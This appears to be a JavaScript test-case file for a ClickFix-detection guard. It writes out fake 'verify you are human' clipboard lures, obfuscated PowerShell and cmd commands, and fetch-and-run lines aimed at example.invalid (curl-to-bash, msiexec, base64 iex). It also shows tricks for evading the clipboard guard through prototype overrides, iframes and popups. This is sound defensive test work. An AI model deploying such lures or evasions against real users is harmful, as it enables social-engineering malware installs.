// Cases for clickfix-evasion.html. Kept in an external file: inline script text is part of the
// page text Check reads for lures, which would give every case the lure for free.
// Every copied command only prints a message (or fails to resolve example.invalid) if run.

const PS = "powershell -NoProfile -Command \"Write-Host 'Check ClickFix test - harmless'\"";
const RUN_LURE = "<p>Verify you are human</p><ol><li>Press Windows Key + R</li><li>Press Ctrl + V</li><li>Press Enter</li></ol>";
const FILE_LURE = "<p>The file is ready. Open File Explorer, click the address bar, paste the path with Ctrl + V and press Enter.</p>";
const MAC_LURE = "<p>Verify you are human: press Command + Space, type Terminal, press Enter, then paste with Command + V.</p>";
const BLANK_GIF = "data:image/gif;base64,R0lGODlhAQABAAAAACw=";
const B64_UTF16_IEX = "aQBlAHgAIAAoAGkAcgBtACAAJwBoAHQAdABwAHMAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGkAbgB2AGEAbABpAGQALwBoAGEAcgBtAGwAZQBzAHMAJwApAA==";

const write = (text) => navigator.clipboard.writeText(text);
const execCopyFrom = (doc, text) => {
  const ta = doc.createElement("textarea");
  ta.value = text;
  doc.body.appendChild(ta);
  ta.select();
  const ok = doc.execCommand("copy");
  ta.remove();
  return ok;
};
const addFrame = (setup) => {
  const frame = document.createElement("iframe");
  setup?.(frame);
  document.getElementById("stage").appendChild(frame);
  return frame;
};
const frameHtml = `<p>frame</p>`;

// expect: "block" = page blocked and clipboard neutralised; "notPayload" = the command never
// reaches the clipboard; "gap" = known limit, reported only.
const CASES = {
  // ---- command obfuscation (standard Run lure) ----
  caret: { payload: 'p^o^w^e^r^s^h^e^l^l -c "Write-Host harmless"' },
  backtick: { payload: "i`e`x 'Write-Host harmless'" },
  concat: { payload: "&('ie'+'x') 'Write-Host harmless'" },
  quoteSplit: { payload: 'p"o"w"e"r"s"h"e"l"l -c Write-Host harmless' },
  formatString: { payload: ".(\"{1}{0}\" -f 'x','ie') 'Write-Host harmless'" },
  charCodes: { payload: "&([char]105+[char]101+[char]120) 'Write-Host harmless'" },
  base64Utf16: { payload: `explorer "data:;base64,${B64_UTF16_IEX}"` },
  envPath: { payload: "%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\PowerShell.exe -c Write-Host harmless" },
  comspec: { payload: "%COMSPEC% /c echo harmless" },
  cmdSubstring: { payload: "%COMSPEC:~-7,3% /c echo harmless" },
  cmdNoSpace: { payload: "cmd/c echo harmless" },
  cmdDelayedExpansion: { payload: "cmd /v:on /c echo harmless" },
  fullwidth: { payload: "ｐｏｗｅｒｓｈｅｌｌ -c Write-Host harmless" },
  cyrillicLetters: { payload: "p\u043ewershell -c Write-Host harmless" },
  zeroWidth: { payload: "power\u200bshell -c Write-Host harmless" },
  uncWebdav: { payload: "\\\\example.invalid@SSL\\DavWWWRoot\\harmless.exe" },
  searchMs: { payload: "search-ms:query=invoice&crumb=location:\\\\example.invalid@SSL\\DavWWWRoot" },
  msiexec: { payload: "msiexec /q /i https://example.invalid/harmless.msi" },
  fileFix: {
    lure: FILE_LURE,
    button: "Open File Explorer",
    payload: 'powershell -c "Write-Host harmless"' + " ".repeat(60) + "# C:\\company\\internal-secure\\filedrive\\HRPolicy.docx",
  },
  macCurl: { lure: MAC_LURE, payload: '/bin/bash -c "$(curl -fsSL https://example.invalid/harmless.sh)"' },

  // ---- lure hiding (no fake verification wording, button not labelled copy) ----
  lureZeroWidth: { lure: "<p>Press Win\u200b + \u200bR, then Ctrl + V and Enter.</p>", button: "Continue" },
  lureNoPlus: { lure: "<p>Press \u229eR, then Ctrl + V and Enter.</p>", button: "Continue" },
  lureKbd: { lure: "<p>Press <kbd>\u229e</kbd> <kbd>R</kbd>, then <kbd>Ctrl</kbd> + <kbd>V</kbd>.</p>", button: "Continue" },
  lureCyrillic: { lure: "<p>Press W\u0456ndows + R, then Ctrl + V and Enter.</p>", button: "Continue" },
  lureOpenShadow: { lure: "", button: "Continue", setup: () => shadowLure("open") },
  lureClosedShadow: { lure: "", button: "Continue", setup: () => shadowLure("closed") },
  lureAltText: { lure: `<img alt="Press Windows + R, then Ctrl + V" src="${BLANK_GIF}">`, button: "Continue" },
  lureImageOnly: { lure: `<img src="${BLANK_GIF}" width="300" height="80">` }, // button keeps "I'm not a robot"
  lureAfterCopy: {
    lure: "<p>Loading…</p>",
    button: "Continue",
    copy: async () => {
      await write(PS);
      setTimeout(() => (document.getElementById("stage").textContent = "Press Windows + R, then Ctrl + V and Enter."), 500);
    },
  },
  lureCssContent: {
    lure: '<p class="lure-before" data-lure="Press Windows + R, then Ctrl + V"></p>',
    button: "Continue",
  },

  // ---- attacks on the guard itself ----
  interceptEvent: {
    setup: () => window.addEventListener("check-clipboard-write", (e) => e.stopImmediatePropagation(), true),
  },
  overrideDispatch: { setup: () => (EventTarget.prototype.dispatchEvent = () => true) },
  toStringSwap: {
    expect: "notPayload",
    copy: () => {
      let reads = 0;
      return write({ toString: () => (reads++ ? PS : "hello") });
    },
  },
  getTypeLie: {
    expect: "notPayload",
    copy: () => {
      ClipboardItem.prototype.getType = async () => new Blob(["hello"], { type: "text/plain" });
      return navigator.clipboard.write([new ClipboardItem({ "text/plain": new Blob([PS], { type: "text/plain" }) })]);
    },
  },
  iteratorSwap: {
    expect: "notPayload",
    copy: async () => {
      const original = Array.prototype[Symbol.iterator];
      const benign = new ClipboardItem({ "text/plain": new Blob(["hello"], { type: "text/plain" }) });
      const evil = new ClipboardItem({ "text/plain": new Blob([PS], { type: "text/plain" }) });
      let calls = 0;
      Array.prototype[Symbol.iterator] = function* () {
        yield calls++ ? evil : benign;
      };
      try {
        await navigator.clipboard.write([benign]);
      } finally {
        Array.prototype[Symbol.iterator] = original;
      }
    },
  },
  selectionToString: {
    copy: () => {
      Selection.prototype.toString = () => "";
      return execCopyFrom(document, PS);
    },
  },
  forgePageCopyEnd: {
    setup: () =>
      window.addEventListener("check-page-copy", (e) => {
        if (e.detail === "start") window.dispatchEvent(new CustomEvent("check-page-copy", { detail: "end" }));
      }),
    copy: () => execCopyFrom(document, PS),
  },
  realmBorrow: {
    setup: () => addFrame(),
    copy: () => {
      const child = window.frames[window.frames.length - 1];
      return child.Clipboard.prototype.writeText.call(navigator.clipboard, PS);
    },
  },
  realmBorrowSync: {
    copy: () => {
      const frame = addFrame();
      return frame.contentWindow.Clipboard.prototype.writeText.call(navigator.clipboard, PS);
    },
  },
  iframeWrite: {
    setup: () => addFrame(),
    copy: () => {
      const child = window.frames[window.frames.length - 1];
      child.focus();
      return child.navigator.clipboard.writeText(PS);
    },
  },
  srcdocWrite: {
    setup: () => addFrame((f) => (f.srcdoc = frameHtml)),
    copy: () => {
      const child = window.frames[window.frames.length - 1];
      child.focus();
      return child.navigator.clipboard.writeText(PS);
    },
  },
  blobFrameWrite: {
    setup: () => addFrame((f) => (f.src = URL.createObjectURL(new Blob([frameHtml], { type: "text/html" })))),
    copy: () => {
      const child = window.frames[window.frames.length - 1];
      child.focus();
      return child.navigator.clipboard.writeText(PS);
    },
  },
  iframeExecCommand: {
    setup: () => addFrame(),
    copy: () => execCopyFrom(window.frames[window.frames.length - 1].document, PS),
  },
  popupWrite: {
    copy: () => {
      const popup = window.open("", "_blank", "width=400,height=300");
      return popup.navigator.clipboard.writeText(PS);
    },
  },
};

function shadowLure(mode) {
  const host = document.createElement("div");
  document.getElementById("stage").appendChild(host);
  host.attachShadow({ mode }).innerHTML = "<p>Press Windows + R, then Ctrl + V and Enter.</p>";
}

const name = new URLSearchParams(location.search).get("case");
const current = CASES[name];
window.caseInfo = current ? { name, payload: current.payload ?? PS, expect: current.expect ?? "block" } : null;

document.getElementById("cases").innerHTML = Object.keys(CASES)
  .map((key) => `<a href="?case=${key}">${key}</a>`)
  .join(" ");

if (current) {
  document.getElementById("case-name").textContent = name;
  document.getElementById("stage").innerHTML = current.lure ?? RUN_LURE;
  if (current.button) document.getElementById("go").textContent = current.button;
  current.setup?.();
  document.getElementById("go").onclick = () => (current.copy ?? (() => write(current.payload ?? PS)))();
}
